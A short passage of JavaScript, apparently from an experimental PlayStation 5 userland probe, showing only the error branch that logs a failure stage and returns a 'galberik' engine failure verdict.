    globalThis.PS5_PROBE_MESSAGE = 'galberik: ' + (e && e.message ? e.message : String(e));
    rawExp('EXP_FAIL', `stage=userland|msg=${msg}|build=${buildId}`);
    rawExp('VERDICT', 'GALBERIK_STOP|' + msg.slice(0, 160));
    setStage('userland', 'error ' + msg.slice(0, 140));
    return { ok: false, verdict: globalThis.PS5_PROBE_MESSAGE, experimental: true, engine: 'galberik' };
  }
}
//#endregion
